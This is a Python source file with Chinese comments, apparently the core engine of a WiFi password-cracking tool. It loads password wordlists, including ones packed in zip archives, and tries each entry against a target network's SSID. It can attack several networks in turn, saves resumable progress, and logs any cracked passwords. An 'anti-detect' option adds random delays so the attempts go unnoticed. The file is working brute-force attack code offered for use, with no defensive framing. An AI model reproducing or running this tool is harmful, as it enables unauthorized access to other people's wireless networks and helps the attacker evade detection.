# -*- coding: UTF-8 -*-
"""
破解引擎模块 - 处理密码破解的核心逻辑
"""
import os
import json
import time
import random
import datetime
import zipfile
from typing import List, Dict, Callable, Optional, Tuple
from .wifi_core import WiFiCore
from utils.path_manager import get_path_manager


class CrackEngine:
    """破解引擎 - 高内聚的破解逻辑封装"""
    
    def __init__(self, wifi_core: WiFiCore):
        self.wifi_core = wifi_core
        self.password_list = []
        self.password_dict = {}
        self.current_password_file = ''
        
        path_mgr = get_path_manager()
        self.progress_file = os.path.join(path_mgr.get_config_dir(), 'crack_progress.json')
        self.results_file = path_mgr.get_results_file()
        self._load_progress()
        
        # 密码字典缓存
        self._password_cache: Dict[str, List[str]] = {}
        self._cache_max_size = 5  # 最多缓存5个密码文件
        
    def load_password_file(self, filepath: str) -> int:
        """
        加载密码文件（支持压缩格式：.zip、.txt），支持缓存
        :param filepath: 密码文件路径
        :return: 加载的密码数量
        """
        if not os.path.exists(filepath):
            raise FileNotFoundError(f"密码文件不存在: {filepath}")
        
        abs_path = os.path.abspath(filepath)
        self.current_password_file = abs_path
        
        # 尝试从缓存加载
        cache_key = self._get_cache_key(abs_path)
        if cache_key in self._password_cache:
            self.password_list = self._password_cache[cache_key].copy()
            return len(self.password_list)
        
        ext = os.path.splitext(filepath)[1].lower()
        
        if ext == '.zip':
            # 加载ZIP压缩文件
            self.password_list = self._load_from_zip(filepath)
        else:
            # 加载普通文本文件
            with open(filepath, 'r', encoding='utf-8', errors='ignore') as f:
                self.password_list = [line.strip() for line in f if line.strip()]
        
        # 保存到缓存
        self._add_to_cache(cache_key, self.password_list)
        
        return len(self.password_list)
    
    def _get_cache_key(self, filepath: str) -> str:
        """
        获取缓存键（包含文件路径和修改时间）
        """
        mtime = os.path.getmtime(filepath)
        return f"{filepath}:{mtime}"
    
    def _add_to_cache(self, key: str, passwords: List[str]):
        """
        添加到缓存
        """
        # 如果缓存已满，移除最早的
        if len(self._password_cache) >= self._cache_max_size:
            first_key = next(iter(self._password_cache))
            del self._password_cache[first_key]
        
        self._password_cache[key] = passwords.copy()
    
    def clear_cache(self):
        """
        清空密码字典缓存
        """
        self._password_cache.clear()
    
    def _load_from_zip(self, zip_path: str) -> List[str]:
        """
        从ZIP文件中加载密码字典
        :param zip_path: ZIP文件路径
        :return: 密码列表
        """
        passwords = []
        with zipfile.ZipFile(zip_path, 'r') as zf:
            # 查找压缩包中的文本文件
            text_files = [f for f in zf.namelist() if f.lower().endswith(('.txt', '.lst', '.dic'))]
            
            if not text_files:
                raise ValueError("ZIP文件中未找到文本密码文件")
            
            # 加载第一个文本文件（或所有文本文件）
            for text_file in text_files:
                with zf.open(text_file, 'r') as f:
                    content = f.read().decode('utf-8', errors='ignore')
                    lines = content.splitlines()
                    passwords.extend([line.strip() for line in lines if line.strip()])
        
        # 去重
        passwords = list(set(passwords))
        return passwords
    
    def load_password_dict(self, filepath: str = 'dict/pwdict.json'):
        """加载密码字典"""
        if os.path.exists(filepath):
            with open(filepath, 'r', encoding='utf-8') as f:
                self.password_dict = json.load(f)
    
    def get_progress(self, ssid: str) -> Optional[Dict]:
        """获取指定WiFi的破解进度"""
        return self._progress_data.get(ssid)
    
    def update_progress(self, ssid: str, last_index: int, total: int, 
                       status: str = "cracking"):
        """更新破解进度"""
        self._progress_data[ssid] = {
            'last_index': last_index,
            'total': total,
            'status': status,
            'last_update': datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S'),
            'progress_percent': round((last_index / total) * 100, 2) if total > 0 else 0
        }
        self._save_progress()
    
    def reset_progress(self, ssid: str = None):
        """重置破解进度"""
        if ssid:
            self._progress_data.pop(ssid, None)
        else:
            self._progress_data.clear()
        self._save_progress()
    
    def crack_single(self, ssid: str, start_callback: Callable = None,
                     progress_callback: Callable = None,
                     success_callback: Callable = None,
                     fail_callback: Callable = None,
                     anti_detect: bool = False,
                     anti_detect_delay: Tuple[int, int] = (3, 8)) -> Tuple[bool, str]:
        """
        破解单个WiFi
        :param ssid: WiFi名称
        :param start_callback: 开始回调
        :param progress_callback: 进度回调 (current, total, password)
        :param success_callback: 成功回调 (password)
        :param fail_callback: 失败回调
        :param anti_detect: 是否启用防检测模式
        :param anti_detect_delay: 防检测延迟范围 (min, max)
        :return: (是否成功, 密码)
        """
        # 检查是否有历史进度
        progress = self.get_progress(ssid)
        start_index = 0
        if progress and progress['status'] == 'cracking':
            start_index = progress['last_index']
        
        total = len(self.password_list)
        
        if start_callback:
            start_callback(total, start_index)
        
        for i, password in enumerate(self.password_list[start_index:], start=start_index):
            # 进度回调 - 先检查是否应该继续
            if progress_callback:
                should_continue = progress_callback(i + 1, total, password)
                if not should_continue:
                    # 用户停止或暂停
                    self.update_progress(ssid, i, total, "paused")
                    return False, None
            
            # 防检测延迟
            if anti_detect:
                delay = random.uniform(anti_detect_delay[0], anti_detect_delay[1])
                time.sleep(delay)
            
            # 尝试连接
            try:
                if self.wifi_core.connect(ssid, password):
                    # 成功
                    self.update_progress(ssid, i + 1, total, "success")
                    self._save_result(ssid, password, True, i + 1, total)
                    if success_callback:
                        success_callback(password)
                    return True, password
            except Exception as e:
                # 连接失败，继续下一个
                pass
            
            # 每10个密码保存一次进度
            if (i + 1) % 10 == 0:
                self.update_progress(ssid, i + 1, total, "cracking")
        
        # 所有密码尝试完毕，失败
        self.update_progress(ssid, total, total, "failed")
        self._save_result(ssid, None, False, total, total)
        if fail_callback:
            fail_callback()
        return False, None
    
    def crack_multiple(self, ssids: List[str], **kwargs) -> Dict[str, Tuple[bool, str]]:
        """
        破解多个WiFi
        :param ssids: WiFi名称列表
        :param kwargs: 传递给crack_single的参数
        :return: {ssid: (是否成功, 密码)}
        """
        results = {}
        for ssid in ssids:
            success, password = self.crack_single(ssid, **kwargs)
            results[ssid] = (success, password)
        return results
    
    def _load_progress(self):
        """加载破解进度"""
        if os.path.exists(self.progress_file):
            with open(self.progress_file, 'r', encoding='utf-8') as f:
                self._progress_data = json.load(f)
        else:
            self._progress_data = {}
    
    def _save_progress(self):
        """保存破解进度"""
        os.makedirs(os.path.dirname(self.progress_file), exist_ok=True)
        with open(self.progress_file, 'w', encoding='utf-8') as f:
            json.dump(self._progress_data, f, indent=4, ensure_ascii=False)
    
    def _save_result(self, ssid: str, password: Optional[str], success: bool,
                    attempted: int, total: int):
        """保存破解结果到日志"""
        os.makedirs(os.path.dirname(self.results_file), exist_ok=True)
        with open(self.results_file, 'a', encoding='utf-8') as f:
            f.write(f"\n{'=' * 60}\n")
            f.write(f"时间: {datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
            f.write(f"WiFi: {ssid}\n")
            f.write(f"状态: {'成功' if success else '失败'}\n")
            if success and password:
                f.write(f"密码: {password}\n")
            f.write(f"尝试: {attempted}/{total}\n")
            f.write(f"{'=' * 60}\n")
